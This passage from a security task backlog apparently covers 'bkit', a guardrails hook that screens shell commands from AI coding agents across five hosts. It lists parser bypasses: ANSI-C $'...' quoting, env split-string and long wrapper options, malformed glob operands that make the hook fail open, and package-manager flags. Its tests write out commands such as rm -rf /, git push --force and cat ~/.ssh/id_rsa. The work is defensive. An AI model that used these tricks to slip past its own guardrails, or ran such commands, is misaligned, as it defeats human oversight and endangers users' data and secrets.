  - **DONE WHEN:** `mayNameKeyFile` in `.bkit/core/hooks/guardrails-tiers.js` guards `new RegExp(...)` against invalid glob character classes (returning `false` instead of throwing `SyntaxError`, and `globSource` sanitizes character-class contents at line 312), all rendered guardrails mirrors are refreshed, and `cat '[z-a]' ~/.ssh/id_rsa`, `cat '[z-a]' .env`, and `cat '[z-a]'; env -u FOO git reset --hard` never throw into host fail-open catches and return their expected `deny` (Codex/OpenCode private-key reads) or `ask` verdicts across all five hosts (per `docs/security.md` § Trust boundaries / § Input validation / § Secrets and `.bkit/core/.bkit/providers.md` § Guardrails)
  - **TEST FIRST:**
    - `.bkit/core/engine/audits/hooks/guardrails-parity.integration.test.ts` `malformed glob operands like [z-a] do not crash guardrails into fail-open bypasses` fails on `cat '[z-a]' ~/.ssh/id_rsa`, `cat '[z-a]' .env`, and `cat '[z-a]'; env -u FOO git reset --hard` throwing `SyntaxError` in `mayNameKeyFile` and returning allow across hosts (`deny` bypassed on Codex/OpenCode, `ask` bypassed on Claude/Cursor/Antigravity/OpenCode)

<!-- bkit:task 21 end -->
<!-- bkit:task 22 start -->

- [ ] **TASK 22:** ANSI-C (`$'...'`) and locale (`$"..."`) quoting in `shell-lex.js` leaves a literal `$` prefix on every quoted token, bypassing all shell `deny`, `ask`, and secret/private-key rules across all five hosts
      **Severity:** HIGH · **Class:** mechanical · **Fixable:** true · **Location:** `.bkit/core/hooks/shell-lex.js:137` · **Round:** 2
  - **DONE WHEN:** `lexShell` (and `matchParen`) in `.bkit/core/hooks/shell-lex.js` handles `$'...'` ANSI-C quoting (omitting the leading `$`, decoding standard backslash escapes including `\'`, `\\`, `\n`, `\r`, `\t`, `\xHH`, `\0NNN`, and marking `unterminated` when unclosed) and `$"..."` locale quoting (omitting the leading `$` and parsing the double-quoted body), all rendered guardrails and ReadGuard mirrors are refreshed, and `bash -c $'git push --force origin main'`, `bash -c $'rm -rf /'`, `rm -rf $'/'`, `$'git' push --force origin main`, `cat $'.env'`, `cat $'id_rsa'`, and `bash -c $'cat ~/.ssh/id_rsa'` receive their expected `deny` or `ask` verdicts across all five hosts (per `docs/security.md` § Trust boundaries / § Input validation and `.bkit/core/.bkit/providers.md` § Guardrails)
  - **TEST FIRST:**
    - `.bkit/core/engine/audits/hooks/guardrails-parity.integration.test.ts` `ANSI-C quoted commands and operands like bash -c $'...' do not bypass deny, ask, or secret tiers` fails on `bash -c $'git push --force origin main'`, `bash -c $'rm -rf /'`, `rm -rf $'/'`, `$'git' push --force origin main`, `cat $'.env'`, and `cat $'id_rsa'` returning allow on all five hosts and `bash -c $'cat ~/.ssh/id_rsa'` downgrading from deny to secret on Codex and OpenCode

<!-- bkit:task 22 end -->
<!-- bkit:task 23 start -->

- [ ] **TASK 23:** Attached/clustered/long `env` split-string forms (`env -S'...'`, `env -iS '...'`, `env --split-string=...`) and long value-taking wrapper options (`env --unset FOO`, `sudo --user root`, `timeout --signal TERM 10`) bypass shell `deny`, `ask`, and Codex/OpenCode private-key `deny` tiers across all five hosts
      **Severity:** HIGH · **Class:** mechanical · **Fixable:** true · **Location:** `.bkit/core/hooks/guardrails-cmd.js:71` · **Round:** 2
  - **DONE WHEN:** `VALUE_OPTIONS` in `.bkit/core/hooks/guardrails-cmd.js` lists long value-taking options for wrappers (`env`: `--unset`, `--chdir`, `--split-string`, `--block-signal`, `--default-signal`, `--ignore-signal`, `--argv0`; `sudo`: `--user`, `--group`, `--host`, `--prompt`, `--close-from`, `--chdir`, `--role`, `--type`, `--other-user`; `timeout`: `--kill-after`, `--signal`; `nice`: `--adjustment`; `stdbuf`: `--input`, `--output`, `--error`), `judge` (lines 346–353) extracts the split-string payload for attached `-S<script>`, clustered `-*S <script>` / `-*S<script>`, `--split-string=<script>`, and `--split-string <script>`, all rendered guardrails mirrors are refreshed, and `env -S'git push --force origin main'`, `env -iS 'rm -rf /'`, `env --split-string='git push --force origin main'`, `env --unset FOO git push --force origin main`, `sudo --user root git push --force origin main`, and `env --unset FOO cat ~/.ssh/id_rsa` enforce the same `deny` verdicts across all five hosts as their bare equivalents (per `docs/security.md` § Trust boundaries and `.bkit/core/.bkit/providers.md` § Guardrails)
  - **TEST FIRST:**
    - `.bkit/core/engine/audits/hooks/guardrails-parity.integration.test.ts` `env split-string variants and long wrapper options do not bypass deny, ask, or private-key tiers` fails on `env -S'git push --force origin main'`, `env -iS 'rm -rf /'`, `env --split-string='git push --force origin main'`, and `env --unset FOO git push --force origin main` returning allow on all five hosts, `sudo --user root git push --force origin main` downgrading from deny to ask, and `env --unset FOO cat ~/.ssh/id_rsa` downgrading from deny to secret on Codex and OpenCode

<!-- bkit:task 23 end -->
<!-- bkit:group 6 end -->

<!-- bkit:group 7 start -->

### TASK GROUP 7: Challenge round 2 findings

<!-- bkit:task 24 start -->

- [ ] **TASK 24:** `shellAskRule` omits option-value specs for `pnpm`, `npm`, and `bun`, allowing package-publish commands with leading directory or filter flags (`pnpm -C`, `pnpm --filter`, `npm --prefix`, `bun --cwd`) to bypass the `ask` tier across all five hosts
      **Severity:** MEDIUM · **Class:** mechanical · **Fixable:** true · **Location:** `.bkit/core/hooks/guardrails-tiers.js:190` · **Round:** 2
  - **DONE WHEN:** `VALUE_OPTIONS` in `.bkit/core/hooks/guardrails-cmd.js` declares value-taking root options for `pnpm` (`-C`, `-F`, `--dir`, `--filter`, `--workspace-concurrency`), `npm` (`-C`, `--prefix`, `--workspace`, `--userconfig`), and `bun` (`--cwd`, `--config`), `shellAskRule` in `.bkit/core/hooks/guardrails-tiers.js` calls `operands(c.words.slice(1), VALUE_OPTIONS[c.program])`, all five rendered `bkit-guardrails` hook mirrors are refreshed, and `pnpm -C packages/pkg publish`, `pnpm --filter @scope/pkg publish`, `npm --prefix packages/pkg publish`, and `bun --cwd packages/pkg publish` return `ask` across all five hosts per `docs/security.md` § Trust boundaries and § Input validation and `.bkit/core/.bkit/providers.md` § Supported hosts.
  - **TEST FIRST:**
    - `.bkit/core/engine/audits/hooks/guardrails-parity.integration.test.ts` `package publish with leading pnpm, npm, or bun directory or filter flags returns ask across all five hosts` fails on `pnpm -C packages/pkg publish`, `pnpm --filter @scope/pkg publish`, `npm --prefix packages/pkg publish`, and `bun --cwd packages/pkg publish` returning `allow` on all five hosts because `operands(c.words.slice(1))` treats the option value as `ops[0]`.

<!-- bkit:task 24 end -->
<!-- bkit:group 7 end -->
